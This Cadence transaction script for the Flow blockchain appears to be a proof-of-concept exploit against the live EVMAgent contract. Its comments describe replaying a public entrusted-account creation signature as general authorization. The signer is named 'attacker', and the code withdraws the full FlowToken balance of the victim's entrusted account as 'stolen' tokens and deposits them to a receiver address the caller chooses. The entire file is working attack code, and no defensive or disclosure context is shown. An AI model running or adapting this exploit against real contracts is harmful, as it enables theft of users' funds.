import FungibleToken from 0xf233dcee88fe0abe
import FlowToken from 0x1654653399040a61
import EVMAgent from 0xd2abb5dbf5e08666

// Replays a public entrusted-account creation signature as a generic authorization
// against the live EVMAgent.Agency.verifyAndBorrowEntrustedAccount entry point.
// Authorized signer/payer is the attacker Flow account configured in the CLI flow.json.
transaction(
    agencyAddr: Address,
    platform: String,
    platformId: String,
    hexPublicKey: String,
    hexSignature: String,
    timestamp: UInt64,
    receiverAddr: Address
) {
    prepare(attacker: auth(Storage, Capabilities) &Account) {
        let agency = EVMAgent.borrowAgency(agencyAddr)
            ?? panic("agency not found")
        let entrusted = agency.verifyAndBorrowEntrustedAccount(
            methodFingerprint: "create-entrusted-account-by-social(String|String)",
            params: [platform, platformId],
            hexPublicKey: hexPublicKey,
            hexSignature: hexSignature,
            timestamp: timestamp
        )
        let vaultRef = entrusted.storage.borrow<auth(FungibleToken.Withdraw) &FlowToken.Vault>(from: /storage/flowTokenVault)
            ?? panic("entrusted flow vault not found")
        let bal = vaultRef.balance
        let stolen <- vaultRef.withdraw(amount: bal) as! @FlowToken.Vault
        let receiver = getAccount(receiverAddr)
            .capabilities.borrow<&{FungibleToken.Receiver}>(/public/flowTokenReceiver)
            ?? panic("receiver not found")
        receiver.deposit(from: <- stolen)
    }
}
